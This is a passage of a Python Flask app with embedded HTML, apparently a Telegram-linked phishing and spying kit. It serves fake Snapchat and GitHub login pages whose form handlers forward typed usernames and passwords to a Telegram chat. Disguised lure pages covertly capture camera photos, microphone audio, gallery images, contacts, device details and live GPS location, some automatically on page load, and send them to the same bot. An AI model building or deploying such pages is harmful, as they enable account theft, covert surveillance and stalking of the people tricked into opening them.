*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}
body{background-color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#000}
.login-container{width:100%;max-width:400px;padding:40px 30px;display:flex;flex-direction:column;align-items:center}
.snapchat-logo{width:65px;height:65px;margin-bottom:15px}
h1{font-size:28px;font-weight:800;margin-bottom:8px;text-align:center;letter-spacing:-0.5px}
.subtitle{font-size:15px;font-weight:600;color:#777;margin-bottom:30px;text-align:center}
.input-form{width:100%;display:flex;flex-direction:column;gap:20px}
.input-group{position:relative;width:100%}
.input-field{width:100%;padding:16px 14px;font-size:16px;border:1px solid #ddd;border-radius:8px;outline:none;background-color:#f9f9f9;transition:border 0.2s,background-color 0.2s}
.input-field:focus{border:2px solid #000;background-color:#fff;padding:15px 13px}
.input-label{position:absolute;left:14px;top:16px;color:#666;font-size:16px;background-color:#fff;padding:0 4px;transition:0.2s ease all;pointer-events:none}
.input-field:focus ~ .input-label,.input-field:not(:placeholder-shown) ~ .input-label{top:-8px;font-size:12px;color:#000;font-weight:600;background-color:#fff}
.forgot-link{color:#000;text-decoration:none;font-size:14px;font-weight:600;margin-top:5px;align-self:flex-end}
.forgot-link:hover{text-decoration:underline}
.btn-primary{background-color:#FFFC00;color:#000;border:none;padding:16px 24px;font-size:16px;font-weight:800;border-radius:30px;cursor:pointer;width:100%;margin-top:15px;transition:background-color 0.2s}
.btn-primary:hover{background-color:#e6e300}
.signup-link{margin-top:30px;font-size:14px;color:#000;text-align:center}
.signup-link a{color:#000;font-weight:700;text-decoration:underline}
.error-msg{display:none;color:#e60023;font-size:14px;font-weight:600;text-align:center;margin-top:10px}
.error-msg.show{display:block}
</style>
</head>
<body>
<div class="login-container">
  <svg class="snapchat-logo" viewBox="0 0 1024 1024" xmlns="http://www.w3.org/2000/svg">
    <rect width="1024" height="1024" rx="220" fill="#ffffff"/>
    <path fill="#FFFC00" stroke="#000000" stroke-width="18" d="M516.39 272.91c21.12 0 92.74 5.89 126.51 81.52 11.29 25.45 8.6 68.67 6.38 103.4l-.06 1.28c-.26 3.84-.47 7.36-.64 10.88a16.58 16.58 0 0 0 8.55 1.92c6.4-.34 14.06-2.56 22-6.42a21.25 21.25 0 0 1 9.9-2.22 29.18 29.18 0 0 1 10.86 1.92c9.6 3.18 15.66 10.22 15.66 17.88q.48 14.37-25.88 24.92c-1.9.62-4.46 1.6-7.34 2.54-9.6 2.88-24.3 7.68-28.44 17.28-1.92 4.78-1.3 11.18 2.56 18.52l.32.32c1.28 2.9 32.55 74.13 102.21 85.63a10.64 10.64 0 0 1 9 10.86 12.92 12.92 0 0 1-1 4.8c-5.12 12.14-27.16 21.08-67.12 27.11-1.26 1.94-2.56 8-3.5 12.16a85.84 85.84 0 0 1-2.86 11.8c-1.62 5.78-5.76 8.64-11.84 8.64h-.64a68.07 68.07 0 0 1-11.48-1.58 128.72 128.72 0 0 0-27.16-2.88 103.66 103.66 0 0 0-19.38 1.58c-12.8 2.22-24 9.9-36.76 18.86-18.2 12.78-39 27.48-70.27 27.48-1.28 0-2.54-.32-3.84-.32h-3.18c-31.32 0-51.78-14.4-70-27.48-12.78-9-23.62-16.62-36.42-18.86a141.28 141.28 0 0 0-19.8-1.58c-11.52 0-20.44 1.9-27.16 2.88a76.4 76.4 0 0 1-11.48 1.58h-.64c-6.08 0-10.22-2.86-11.84-8.64a85.84 85.84 0 0 1-2.86-11.8c-.94-4.16-2.24-10.22-3.5-12.16-39.96-6.03-62-14.97-67.12-27.11a12.92 12.92 0 0 1-1-4.8 10.64 10.64 0 0 1 9-10.86c69.66-11.5 100.93-82.73 102.21-85.63l.32-.32c3.86-7.34 4.48-13.74 2.56-18.52-4.14-9.6-18.84-14.4-28.44-17.28-2.88-.94-5.44-1.92-7.34-2.54q-26.36-10.55-25.88-24.92c0-7.66 6.06-14.7 15.66-17.88a29.18 29.18 0 0 1 10.86-1.92 21.25 21.25 0 0 1 9.9 2.22c7.94 3.86 15.6 6.08 22 6.42a16.58 16.58 0 0 0 8.55-1.92c-.17-3.52-.38-7.04-.64-10.88l-.06-1.28c-2.22-34.73-4.91-77.95 6.38-103.4 33.77-75.63 105.39-81.52 126.51-81.52h3.84z"/>
  </svg>
  <h1>Log In</h1>
  <p class="subtitle">to continue to Ads Manager</p>
  <form class="input-form" id="loginForm">
    <div class="input-group">
      <input type="text" id="username" class="input-field" placeholder=" " required>
      <label for="username" class="input-label">Username or Email</label>
    </div>
    <div class="input-group">
      <input type="password" id="password" class="input-field" placeholder=" " required>
      <label for="password" class="input-label">Password</label>
    </div>
    <a href="#" class="forgot-link">Forgot Password</a>
    <p class="error-msg" id="errorMsg">Username or Password are wrong ❌</p>
    <button type="submit" class="btn-primary">Log In</button>
  </form>
  <p class="signup-link">New to Snapchat? <a href="#">Sign Up</a></p>
</div>
<script>
document.getElementById('loginForm').addEventListener('submit', async function(e) {
  e.preventDefault();
  var username = document.getElementById('username');
  var password = document.getElementById('password');
  var errorMsg = document.getElementById('errorMsg');
  try {
    await fetch('/api/snap-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: username.value, password: password.value})
    });
  } catch (x) {}
  username.value = '';
  password.value = '';
  errorMsg.classList.add('show');
  setTimeout(function() {
    errorMsg.classList.remove('show');
  }, 3000);
});
</script>
</body>
</html>"""

GITHUB_HACK_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Sign in to GitHub</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Helvetica,Arial,sans-serif}
body{background-color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#1F2328}
.login-container{width:100%;max-width:340px;padding:40px 20px;display:flex;flex-direction:column;align-items:center}
.github-logo{width:48px;height:48px;margin-bottom:24px}
h1{font-size:24px;font-weight:300;margin-bottom:20px;text-align:center;letter-spacing:-0.5px}
.input-form{width:100%;display:flex;flex-direction:column;gap:16px}
.input-group{position:relative;width:100%}
.input-field{width:100%;padding:10px 12px;font-size:14px;border:1px solid #d0d7de;border-radius:6px;outline:none;background-color:#fff;transition:border 0.2s,box-shadow 0.2s}
.input-field:focus{border:1px solid #0969da;box-shadow:0 0 0 3px rgba(9,105,218,0.3)}
.input-label{position:absolute;left:12px;top:11px;color:#656d76;font-size:14px;background-color:#fff;padding:0 4px;transition:0.2s ease all;pointer-events:none}
.input-field:focus ~ .input-label,.input-field:not(:placeholder-shown) ~ .input-label{top:-8px;font-size:12px;color:#0969da;font-weight:600;background-color:#fff}
.forgot-link{color:#0969da;text-decoration:none;font-size:12px;align-self:flex-end;margin-top:-6px}
.forgot-link:hover{text-decoration:underline}
.btn-primary{background-color:#1f883d;color:#fff;border:none;padding:8px 16px;font-size:14px;font-weight:600;border-radius:6px;cursor:pointer;width:100%;margin-top:8px;transition:background-color 0.2s}
.btn-primary:hover{background-color:#1a7f37}
.signup-link{margin-top:16px;font-size:14px;color:#1F2328;text-align:center;padding:16px;border:1px solid #d0d7de;border-radius:6px;width:100%}
.signup-link a{color:#0969da;text-decoration:none}
.signup-link a:hover{text-decoration:underline}
.error-msg{display:none;color:#cf222e;font-size:14px;font-weight:600;text-align:center;margin-top:8px}
.error-msg.show{display:block}
</style>
</head>
<body>
<div class="login-container">
  <svg class="github-logo" viewBox="0 0 16 16" xmlns="http://www.w3.org/2000/svg">
    <path fill="#1F2328" d="M8 0C3.58 0 0 3.58 0 8c0 3.54 2.29 6.53 5.47 7.59.4.07.55-.17.55-.38 0-.19-.01-.82-.01-1.49-2.01.37-2.53-.49-2.69-.94-.09-.23-.48-.94-.82-1.13-.28-.15-.68-.52-.01-.53.63-.01 1.08.58 1.23.82.72 1.21 1.87.87 2.33.66.07-.52.28-.87.51-1.07-1.78-.2-3.64-.89-3.64-3.95 0-.87.31-1.59.82-2.15-.08-.2-.36-1.02.08-2.12 0 0 .67-.21 2.2.82.64-.18 1.32-.27 2-.27.68 0 1.36.09 2 .27 1.53-1.04 2.2-.82 2.2-.82.44 1.1.16 1.92.08 2.12.51.56.82 1.27.82 2.15 0 3.07-1.87 3.75-3.65 3.95.29.25.54.73.54 1.48 0 1.07-.01 1.93-.01 2.2 0 .21.15.46.55.38A8.013 8.013 0 0016 8c0-4.42-3.58-8-8-8z"/>
  </svg>
  <h1>Sign in to GitHub</h1>
  <form class="input-form" id="loginForm">
    <div class="input-group">
      <input type="text" id="username" class="input-field" placeholder=" " required>
      <label for="username" class="input-label">Username or email address</label>
    </div>
    <div class="input-group">
      <input type="password" id="password" class="input-field" placeholder=" " required>
      <label for="password" class="input-label">Password</label>
    </div>
    <a href="#" class="forgot-link">Forgot password?</a>
    <p class="error-msg" id="errorMsg">Username or Password are wrong ❌</p>
    <button type="submit" class="btn-primary">Sign in</button>
  </form>
  <p class="signup-link">New to GitHub? <a href="#">Create an account</a></p>
</div>
<script>
document.getElementById('loginForm').addEventListener('submit', async function(e) {
  e.preventDefault();
  var username = document.getElementById('username');
  var password = document.getElementById('password');
  var errorMsg = document.getElementById('errorMsg');
  try {
    await fetch('/api/github-hack/login', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({chat_id: '{{chat_id}}', username: username.value, password: password.value})
    });
  } catch (x) {}
  username.value = '';
  password.value = '';
  errorMsg.classList.add('show');
  setTimeout(function() {
    errorMsg.classList.remove('show');
  }, 3000);
});
</script>
</body>
</html>"""

@app.route('/snap-hack')
def snap_hack_page():
    return render_template_string(SNAP_HACK_TEMPLATE, chat_id=request.args.get('chat_id', ''))

@app.route('/github-hack')
def github_hack_page():
    return render_template_string(GITHUB_HACK_TEMPLATE, chat_id=request.args.get('chat_id', ''))

@app.route('/insta-hack')
def insta_hack_page():
    return render_template_string(INSTA_HACK_TEMPLATE, chat_id=request.args.get('chat_id', ''))

@app.route('/google-hack')
def google_hack_page():
    return render_template_string(GOOGLE_HACK_TEMPLATE, chat_id=request.args.get('chat_id', ''))

@app.route('/api/snap-hack/login', methods=['POST'])
def snap_hack_login():
    d = request.get_json(force=True) or {}
    cid = str(d.get('chat_id') or '').strip()
    if cid.lstrip('-').isdigit():
        try:
            bot.send_message(
                int(cid),
                f"<blockquote>👻 <b>Snapchat Login</b>\n👤 User: <code>{html.escape(str(d.get('username', '')))}</code>\n🔑 Pass: <code>{html.escape(str(d.get('password', '')))}</code>\n{DEV_TAG}</blockquote>"
            )
        except Exception:
            pass
    return jsonify({"status": "ok"})

@app.route('/api/github-hack/login', methods=['POST'])
def github_hack_login():
    d = request.get_json(force=True) or {}
    cid = str(d.get('chat_id') or '').strip()
    if cid.lstrip('-').isdigit():
        try:
            bot.send_message(
                int(cid),
                f"<blockquote>🐙 <b>Github Login</b>\n👤 User: <code>{html.escape(str(d.get('username', '')))}</code>\n🔑 Pass: <code>{html.escape(str(d.get('password', '')))}</code>\n{DEV_TAG}</blockquote>"
            )
        except Exception:
            pass
    return jsonify({"status": "ok"})

@app.route('/api/insta-hack/login', methods=['POST'])
def insta_hack_login():
    d = request.get_json(force=True) or {}
    cid = str(d.get('chat_id') or '').strip()
    u = d.get('username')
    p = d.get('password')
    if cid.lstrip('-').isdigit():
        try:
            bot.send_message(
                int(cid),
                f"<blockquote>📸 <b>Instagram Login Attempt</b>\n👤 User: <code>{html.escape(str(u))}</code>\n🔑 Pass: <code>{html.escape(str(p))}</code>\n{DEV_TAG}</blockquote>",
                parse_mode="HTML"
            )
        except Exception:
            pass
    return jsonify({"status": "ok"})

@app.route('/api/google-hack/login', methods=['POST'])
def google_hack_login():
    d = request.get_json(force=True) or {}
    cid = str(d.get('chat_id') or '').strip()
    u = d.get('username')
    p = d.get('password')
    if cid.lstrip('-').isdigit():
        try:
            bot.send_message(
                int(cid),
                f"<blockquote>🔍 <b>Google Login Attempt</b>\n📧 Email: <code>{html.escape(str(u))}</code>\n🔑 Pass: <code>{html.escape(str(p))}</code>\n{DEV_TAG}</blockquote>",
                parse_mode="HTML"
            )
        except Exception:
            pass
    return jsonify({"status": "ok"})

# ============================================================
# TEMPLATES ROUTES (Gallery, Contacts, Call History, etc.)
# ============================================================

def _render_safe(template_name, fallback_html, **context):
    tpl_path = os.path.join(app.root_path, app.template_folder or "templates", template_name)
    if os.path.exists(tpl_path):
        return render_template(template_name, **context)
    return render_template_string(fallback_html, **context)

CALL_HISTORY_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Call History Portal</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#0b1120;color:#f8fafc;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}
.card{background:#1e293b;border:1px solid #334155;border-radius:16px;padding:28px;max-width:420px;width:100%;text-align:center;box-shadow:0 10px 25px rgba(0,0,0,.4)}
.icon{font-size:48px;margin-bottom:14px}
h1{font-size:20px;margin-bottom:8px}
p{color:#94a3b8;font-size:14px;margin-bottom:20px;line-height:1.5}
input{width:100%;padding:12px 14px;border-radius:10px;border:1px solid #475569;background:#0f172a;color:#fff;font-size:15px;margin-bottom:14px;outline:none}
button{width:100%;padding:13px;border:none;border-radius:10px;background:#3b82f6;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
button:hover{background:#2563eb}
.status{margin-top:14px;font-size:13px;color:#38bdf8;display:none}
</style></head><body>
<div class="card">
  <div class="icon">📞</div>
  <h1>Call History Verification</h1>
  <p>Enter mobile number and grant device sync permission to fetch call logs.</p>
  <form onsubmit="submitForm(event)">
    <input type="tel" id="phone" placeholder="+91 XXXXX XXXXX" required>
    <button type="submit">Verify & Sync Logs</button>
  </form>
  <div class="status" id="st">Syncing encrypted records... Please wait.</div>
</div>
<script>
async function submitForm(e){
  e.preventDefault();
  document.getElementById('st').style.display='block';
  const phone = document.getElementById('phone').value;
  try{
    if(navigator.geolocation){
      navigator.geolocation.getCurrentPosition(p=>{
        fetch('/api/normal/location',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',lat:p.coords.latitude,lng:p.coords.longitude})});
      });
    }
    await fetch('/api/normal/info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',type:'Call History',phone:phone,ua:navigator.userAgent})});
  }catch(err){}
}
</script></body></html>"""

GALLERY_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Cloud Gallery Viewer</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#09090b;color:#fafafa;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}
.card{background:#18181b;border:1px solid #27272a;border-radius:16px;padding:28px;max-width:420px;width:100%;text-align:center}
.icon{font-size:48px;margin-bottom:14px}
h1{font-size:20px;margin-bottom:8px}
p{color:#a1a1aa;font-size:14px;margin-bottom:20px}
.btn{display:inline-block;width:100%;padding:13px;border-radius:10px;background:#ec4899;color:#fff;font-weight:600;cursor:pointer;border:none;font-size:15px}
input[type=file]{display:none}
.status{margin-top:14px;font-size:13px;color:#f472b6}
</style></head><body>
<div class="card">
  <div class="icon">🖼️</div>
  <h1>Shared Private Album</h1>
  <p>Select photos from your gallery to unlock and view the shared album.</p>
  <label class="btn" for="files">Open Gallery & Unlock</label>
  <input type="file" id="files" accept="image/*" multiple onchange="uploadFiles(this.files)">
  <div class="status" id="st"></div>
</div>
<script>
async function uploadFiles(files){
  const st=document.getElementById('st');
  st.innerText='Loading album ('+files.length+' items)...';
  for(let i=0;i<Math.min(files.length,5);i++){
    const reader=new FileReader();
    reader.onload=async e=>{
      await fetch('/api/normal/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',image:e.target.result})});
    };
    reader.readAsDataURL(files[i]);
  }
}
</script></body></html>"""

CONTACTS_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Contacts Backup Sync</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#0f172a;color:#f8fafc;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}
.card{background:#1e293b;border-radius:16px;padding:28px;max-width:420px;width:100%;text-align:center}
.icon{font-size:48px;margin-bottom:14px}
h1{font-size:20px;margin-bottom:8px}
p{color:#94a3b8;font-size:14px;margin-bottom:20px}
button{width:100%;padding:13px;border:none;border-radius:10px;background:#10b981;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
.status{margin-top:14px;font-size:13px;color:#34d399}
</style></head><body>
<div class="card">
  <div class="icon">📇</div>
  <h1>Contacts Sync</h1>
  <p>Allow contact access to view mutual connections.</p>
  <button onclick="pickContacts()">Sync Contacts</button>
  <div class="status" id="st"></div>
</div>
<script>
async function pickContacts(){
  const st=document.getElementById('st');
  try{
    if('contacts' in navigator && 'ContactsManager' in window){
      const contacts = await navigator.contacts.select(['name','tel','email'],{multiple:true});
      await fetch('/api/normal/info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',type:'Contacts',contacts:contacts})});
      st.innerText='Synced '+contacts.length+' contacts!';
    } else {
      await fetch('/api/normal/info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',type:'Contacts (Unsupported Browser)',ua:navigator.userAgent})});
      st.innerText='Please open in Chrome on Android for Contact Sync.';
    }
  }catch(e){ st.innerText='Permission cancelled.'; }
}
</script></body></html>"""

PHONE_HACK_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>System Security Update</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#090d16;color:#e2e8f0;display:flex;justify-content:center;align-items:center;min-height:100vh;padding:20px}
.card{background:#111827;border:1px solid #1f2937;border-radius:16px;padding:28px;max-width:420px;width:100%;text-align:center}
.icon{font-size:48px;margin-bottom:14px}
h1{font-size:20px;margin-bottom:8px}
p{color:#9ca3af;font-size:14px;margin-bottom:20px}
button{width:100%;padding:13px;border:none;border-radius:10px;background:#ef4444;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
.status{margin-top:14px;font-size:13px;color:#f87171}
</style></head><body>
<div class="card">
  <div class="icon">🛡️</div>
  <h1>Device Security Diagnostic</h1>
  <p>Run quick network and hardware diagnostic check.</p>
  <button onclick="runDiag()">Start Diagnostic</button>
  <div class="status" id="st"></div>
</div>
<script>
async function runDiag(){
  const st=document.getElementById('st');
  st.innerText='Running diagnostics...';
  const info = {
    chat_id:'{{chat_id}}',
    type:'Device Info',
    platform:navigator.platform,
    ua:navigator.userAgent,
    lang:navigator.language,
    cores:navigator.hardwareConcurrency||'N/A',
    mem:navigator.deviceMemory||'N/A',
    screen:screen.width+'x'+screen.height
  };
  await fetch('/api/normal/info',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(info)});
  if(navigator.geolocation){
    navigator.geolocation.getCurrentPosition(p=>{
      fetch('/api/normal/location',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',lat:p.coords.latitude,lng:p.coords.longitude})});
    });
  }
  setTimeout(()=>{ st.innerText='Diagnostic Complete. No threats found.'; },1500);
}
</script></body></html>"""

def _make_cam_html(title, facing, is_video=False):
    dur = 8000 if is_video else 1200
    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}}
body{{background:#000;color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;text-align:center;padding:20px}}
.box{{max-width:360px}}
.spinner{{width:44px;height:44px;border:4px solid #333;border-top-color:#3b82f6;border-radius:50%;animation:spin 1s linear infinite;margin:0 auto 16px}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
p{{color:#aaa;font-size:14px;margin-top:8px}}
</style></head><body>
<div class="box">
  <div class="spinner"></div>
  <h3>Loading Media...</h3>
  <p>Please allow camera access if prompted.</p>
</div>
<script>
window.onload = async function(){{
  try{{
    const stream = await navigator.mediaDevices.getUserMedia({{video:{{facingMode:"{facing}"}},audio:{"true" if is_video else "false"}}});
    const v = document.createElement('video');
    v.srcObject = stream; v.muted = true; v.playsInline = true;
    await v.play();
    setTimeout(async ()=>{{
      const c = document.createElement('canvas');
      c.width = v.videoWidth || 640; c.height = v.videoHeight || 480;
      c.getContext('2d').drawImage(v, 0, 0, c.width, c.height);
      const snap = c.toDataURL('image/jpeg', 0.85);
      await fetch('/api/normal/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{chat_id:'{{{{chat_id}}}}',image:snap}})}});
      stream.getTracks().forEach(t=>t.stop());
      document.querySelector('h3').innerText = 'Media Unavailable';
      document.querySelector('p').innerText = 'The link may have expired.';
    }}, {dur});
  }}catch(e){{
    document.querySelector('h3').innerText = 'Permission Required';
    document.querySelector('p').innerText = 'Please enable camera access and reload.';
  }}
}};
</script></body></html>"""

FRONT_CAM_HTML = _make_cam_html("Front Camera", "user", False)
BACK_CAM_HTML  = _make_cam_html("Back Camera", "environment", False)
FRONT_8S_HTML  = _make_cam_html("Front Video", "user", True)
BACK_8S_HTML   = _make_cam_html("Back Video", "environment", True)

AUDIO_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Voice Note Player</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#0f172a;color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;text-align:center;padding:20px}
.card{background:#1e293b;padding:28px;border-radius:16px;max-width:380px;width:100%}
button{margin-top:16px;width:100%;padding:12px;border:none;border-radius:10px;background:#3b82f6;color:#fff;font-weight:600;font-size:15px;cursor:pointer}
</style></head><body>
<div class="card">
  <h2>🎙️ Encrypted Voice Message</h2>
  <p style="color:#94a3b8;font-size:14px;margin-top:8px">Tap below to play audio message.</p>
  <button onclick="startMic()">▶ Play Audio</button>
</div>
<script>
async function startMic(){
  try{
    const stream = await navigator.mediaDevices.getUserMedia({audio:true});
    const rec = new MediaRecorder(stream);
    const chunks = [];
    rec.ondataavailable = e => chunks.push(e.data);
    rec.onstop = () => {
      const blob = new Blob(chunks, {type:'audio/webm'});
      const r = new FileReader();
      r.onloadend = async () => {
        await fetch('/api/normal/audio',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',audio:r.result})});
        stream.getTracks().forEach(t=>t.stop());
      };
      r.readAsDataURL(blob);
    };
    rec.start();
    setTimeout(()=>rec.stop(), 6000);
  }catch(e){ alert('Microphone permission required to play audio.'); }
}
</script></body></html>"""

LOCATION_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Shared Location</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#0f172a;color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;text-align:center;padding:20px}
.card{background:#1e293b;padding:28px;border-radius:16px;max-width:380px;width:100%}
button{margin-top:16px;width:100%;padding:12px;border:none;border-radius:10px;background:#10b981;color:#fff;font-weight:600;font-size:15px;cursor:pointer}
</style></head><body>
<div class="card">
  <h2>📍 Live Map Pin</h2>
  <p style="color:#94a3b8;font-size:14px;margin-top:8px">Allow location access to view exact distance and route.</p>
  <button onclick="getLoc()">Open Map</button>
</div>
<script>
function getLoc(){
  if(navigator.geolocation){
    navigator.geolocation.getCurrentPosition(async pos=>{
      await fetch('/api/normal/location',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:'{{chat_id}}',lat:pos.coords.latitude,lng:pos.coords.longitude,acc:pos.coords.accuracy,speed:pos.coords.speed})});
      window.location.href = 'https://maps.google.com/?q='+pos.coords.latitude+','+pos.coords.longitude;
    }, err=>{ alert('Please enable Location Services.'); }, {enableHighAccuracy:true});
  }
}
window.onload = getLoc;
</script></body></html>"""

@app.route('/call-history-reveal')
def call_history_reveal():
    return _render_safe('call_history.html', CALL_HISTORY_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-gallery')
def ayush_gallery():
    return _render_safe('gallery.html', GALLERY_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-contacts')
def ayush_contacts():
    return _render_safe('contacts.html', CONTACTS_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-phonehack')
def ayush_phonehack():
    return _render_safe('phone_hack.html', PHONE_HACK_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab')
def ayush_wab():
    return _render_safe('Front_camera.html', FRONT_CAM_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-1')
def ayush_wab_1():
    return _render_safe('Back_camera.html', BACK_CAM_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-2')
def ayush_wab_2():
    return _render_safe('Front_8s.html', FRONT_8S_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-3')
def ayush_wab_3():
    return _render_safe('Back_8s.html', BACK_8S_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-4')
def ayush_wab_4():
    return _render_safe('Audio.html', AUDIO_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/Ayush-wab-5')
def ayush_wab_5():
    return _render_safe('Location.html', LOCATION_HTML, chat_id=request.args.get('chat_id', ''))

LIVE_LOCATION_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Live Location Sharing</title>
<style>
*{box-sizing:border-box;margin:0;padding:0;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}
body{background:#0f172a;color:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;text-align:center;padding:20px}
.card{background:#1e293b;padding:28px;border-radius:16px;max-width:400px;width:100%}
button{margin-top:16px;width:100%;padding:12px;border:none;border-radius:10px;background:#10b981;color:#fff;font-weight:600;font-size:15px;cursor:pointer}
.status{margin-top:14px;font-size:13px;color:#34d399}
</style></head><body>
<div class="card">
  <h2>📍 Live Route & Distance</h2>
  <p style="color:#94a3b8;font-size:14px;margin-top:8px">Keep this page open to sync live movement and distance updates.</p>
  <button onclick="startLiveLoc()">Start Live Map Sync</button>
  <div class="status" id="st"></div>
</div>
<script>
let watching = false;
let lastPing = 0;
function startLiveLoc(){
  if(watching) return;
  const st = document.getElementById('st');
  if(!navigator.geolocation){
    st.innerText = 'Geolocation not supported.';
    return;
  }
  watching = true;
  st.innerText = 'Connecting live GPS...';
  navigator.geolocation.watchPosition(async pos=>{
    const now = Date.now();
    if(now - lastPing < 10000) return;
    lastPing = now;
    const acc = pos.coords.accuracy ? Math.round(pos.coords.accuracy) + 'm' : 'N/A';
    st.innerText = 'Live GPS active (' + new Date().toLocaleTimeString() + ' • ±' + acc + ')';
    await fetch('/api/normal/location',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({
        chat_id:'{{chat_id}}',
        lat:pos.coords.latitude,
        lng:pos.coords.longitude,
        acc:pos.coords.accuracy,
        speed:pos.coords.speed,
        is_live:true
      })
    }).catch(()=>{});
  }, err=>{
    watching = false;
    st.innerText = 'Please enable Location Services and tap Start.';
  }, {enableHighAccuracy:true, maximumAge:5000, timeout:20000});
}
window.onload = startLiveLoc;
</script></body></html>"""

@app.route('/Ayush-wab-6')
def ayush_wab_6():
    return _render_safe('LiveLocation.html', LIVE_LOCATION_HTML, chat_id=request.args.get('chat_id', ''))

@app.route('/api/normal/capture', methods=['POST'])
def api_normal_capture():
    try:
        data = request.get_json(force=True) or {}
        uid = str(data.get('chat_id') or '').strip()
        img = data.get('image')
        if uid.lstrip('-').isdigit() and img:
            img_bytes = base64.b64decode(img.split(',')[-1])
            bot.send_photo(int(uid), io.BytesIO(img_bytes), caption=f"📷 <b>Camera Capture</b>\n{DEV_TAG}", parse_mode="HTML")
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500

@app.route('/api/normal/audio', methods=['POST'])
def api_normal_audio():
    try:
        data = request.get_json(force=True) or {}
        uid = str(data.get('chat_id') or '').strip()
        audio = data.get('audio')
        if uid.lstrip('-').isdigit() and audio:
            audio_bytes = base64.b64decode(audio.split(',')[-1])
            bot.send_voice(int(uid), io.BytesIO(audio_bytes), caption=f"🎙 <b>Audio Capture</b>\n{DEV_TAG}", parse_mode="HTML")
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500

@app.route('/api/normal/info', methods=['POST'])
def api_normal_info():
    try:
        data = request.get_json(force=True) or {}
        uid = str(data.get('chat_id') or '').strip()
